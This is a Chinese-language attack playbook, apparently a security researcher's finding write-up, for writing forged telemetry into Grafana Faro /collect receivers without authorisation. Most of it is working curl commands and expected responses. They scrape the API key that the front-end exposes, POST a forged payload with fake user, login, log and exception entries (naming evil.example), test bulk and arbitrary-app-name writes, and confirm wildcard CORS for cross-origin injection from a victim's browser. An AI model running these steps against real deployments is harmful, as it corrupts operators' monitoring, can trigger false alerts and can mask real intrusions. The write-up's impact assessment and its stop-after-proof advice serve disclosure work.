# Grafana Faro /collect 未授权遥测写入（弱 API key + CORS 全开）

## 适用面
任何自建/托管 Grafana Faro receiver（Go 实现，默认端点 `POST /collect`），前端通过 `window.SERVER_DATA` 或打包后的 env 配置下发 `FARO_API_KEY` + `FARO_URL`。
Faro 上游只做 header `x-api-key` 校验；实际部署里 key 常被写成占位弱值（6~8 位数字）并明文内联进 HTML，等于公开凭据。
本文档的判据与载荷对任意 Faro 部署通用，把 `<RUM_HOST>` / `<FRONT_HOST>` 换成目标即可。

## 前置条件
- RUM/埋点域名公网可达（常与主站不同域：`rum.<domain>` / `faro.<domain>`）。
- 认证只在 header `x-api-key`；query、Cookie、`Authorization: Bearer|Basic`、`X-Faro-ApiKey`、`X-Scope-OrgID` 均无效。
- 执行机挂系统代理/代理池时**必须** `curl --noproxy '*'`（Python 用 `trust_env=False`），否则代理页会返回 200 + 无关 HTML，造成「写入成功」的假阳性。
- 零账号、零 Cookie、零会话；只需一个 POST。

## 0) 指纹：确认是 Faro receiver
- 错误回显是 Go 结构体，例如：
  `json: cannot unmarshal string into Go struct field Exception.exceptions.stacktrace of type payload.Stacktrace`
  → 后端为 Go Faro receiver。
- 响应体极短（`ok`，2 字节），常带 `x-source: bb` 之类上游标识。
- 路径 `/collect` 是 Faro 默认；`/v1/logs`、`/otlp/v1/logs`、`/ingest`、`/collector`、`/faro`、`/push`、`/logs`、`/metrics`、`/config` 均 404。

## 1) 从前端配置取 key（核心）
```bash
curl -sk --noproxy '*' -A 'Mozilla/5.0' https://<FRONT_HOST>/ | grep -n -i 'faro\|SERVER_DATA'
```
判据（实测形态）：
```
19:      window.SERVER_DATA = '{ "FARO_ENVIRONMENT": "production",
      "FARO_API_KEY": "12345678",
      "FARO_URL": "https://rum.<domain>/collect",
      "FARO_TRACING_ENABLED": "true",
      "FARO_APP_NAME": "frontend-companies" }';
```
HTML 里没有时，依次翻 `/assets/*.js`、`/config.js`、`/env.js`、`/settings.json`、`/static/js/main.*.js`，grep `FARO_API_KEY|faro`。
注意：同一个 `window.SERVER_DATA` 里常还夹着别的厂商 key（Amplitude/Firebase/GTM 等），只取 `FARO_API_KEY`，其余不要外带。

## 2) 基线对照：确认端点存在且在要 key
```bash
curl -sk --noproxy '*' -D- -X POST https://<RUM_HOST>/collect \
  -H 'Content-Type: application/json' -d '{}'
```
```
HTTP/2 401
API key not provided or incorrect
```
对照是必须的：没有 401 基线，后面 202 无法与「端点本来就不校验」区分。

## 3) 写入伪造载荷 → 202 ok
```bash
curl -sk --noproxy '*' -D- -X POST https://<RUM_HOST>/collect \
  -H 'Content-Type: application/json' \
  -H 'x-api-key: <FARO_API_KEY>' \
  --data-binary @faro_forge.json
```
`faro_forge.json`：
```json
{
  "meta": {
    "sdk": {"name": "evil-sdk", "version": "9.9"},
    "app": {"name": "frontend-companies", "environment": "production"},
    "page": {"url": "https://evil.example/steal"},
    "user": {"email": "probe@evil.example", "id": "evil"}
  },
  "events": [
    {"name": "fake_login_success", "domain": "browser",
     "timestamp": "2026-11-09T22:00:00Z", "attributes": {"uid": "777"}}
  ],
  "logs": [
    {"message": "fake injected log entry", "level": "error", "context": {"src": "evil"}}
  ],
  "measurements": [
    {"type": "fake_metric", "values": {"v": 1337}}
  ],
  "exceptions": [
    {"type": "Error", "value": "fake exception",
     "stacktrace": {"frames": [{"filename": "evil.js", "function": "evil", "lineno": 1}]}}
  ]
}
```
成功判据：
```
HTTP/2 202
content-length: 2
x-source: bb

ok
```
202 而非 200 是关键——服务端异步接收，不返回任何 ID，也**没有读取接口**可以回读。

## 4) 放大判定：无 schema / 无来源 / 无配额校验
三项分别独立、都能各自判定：
- 任意应用名：`meta.app.name = "pwned-app-xxx"` → 202 ok（可在后端造出全新服务名，污染 dashboard/告警维度）。
- 批量：`events` 堆到 500 条（~55KB 单请求）→ 202 ok。
- 宽松 Content-Type：`-H 'Content-Type: text/plain'` → 202 ok。

注意 `attributes` 的值必须是字符串，传对象/数字会触发 Go unmarshal 错误（错误信息本身可用于确认版本结构）。

## 5) CORS：任意网页可借受害者浏览器跨源注入
```bash
curl -sk --noproxy '*' -D- -X OPTIONS https://<RUM_HOST>/collect \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type,x-api-key'
```
```
HTTP/2 204
access-control-allow-origin: *
access-control-allow-methods: POST
access-control-allow-headers: content-type,x-api-key
```
带 `Origin` 的实际 POST 同样返回 202 + `access-control-allow-origin: *`。
因为 key 本身就在前端公开，任何第三方页面都能内联一份 JS，在受害者浏览器里向生产遥测管道写入伪造事件——不需要受害者做任何事，只要有站点嵌入即可。

## 影响与边界（分级依据）
- 成立的影响：污染生产可观测性数据——伪造用户身份/会话、伪造「登录成功」、注入 error 级日志与异常、自定义 metric，可触发误报告警，也可用大量噪音掩盖真实攻击痕迹。
- 不成立的影响：收集器**没有读取接口**（GET/PUT → 405，其余路径 404），拿不到已有遥测数据，也拿不到用户信息；未取得任何权限或客户数据。因此定 medium，不升 high。
- `meta.user.*`、`page.url` 由客户端完全控制，属设计如此，别把它当成「注入成功即拿到该用户身份」。

## 已证否的路线（别重复试）
| 尝试 | 结果 |
|---|---|
| `?apiKey=` / `?api_key=` 传 key | 401 |
| `Authorization: Bearer <key>` / `Basic` | 401 |
| `X-Faro-ApiKey` / `X-Scope-OrgID` 头 | 401 |
| 错误 key（如 `12345679`） | 401 |
| `GET` / `PUT` `/collect` | 405 |
| `/api/v1/collect`、`/collector`、`/faro`、`/otlp/v1/logs`、`/v1/logs`、`/v1/traces`、`/push`、`/logs`、`/ingest`、`/metrics`、`/config` | 404 |
| `/debug` | 被前置 WAF（Azure App Gateway）拦成 ~58x 字节 403 页；源站与 Front Door 两条路径表现一致 |

## 复现清单
1. 找 `rum.*` / `faro.*` 子域 → `POST /collect` 裸请求拿 401 基线。
2. 抓主站 HTML / JS，grep `FARO_API_KEY`。
3. 带 `x-api-key` 发 `faro_forge.json` → 期望 202 `ok`。
4. 换 app 名 + 500 条批量，确认无校验。
5. `OPTIONS` + `Origin` 确认 ACAO `*`。
6. 只写 1 条 + 1 批作证明即停，不要持续灌数据。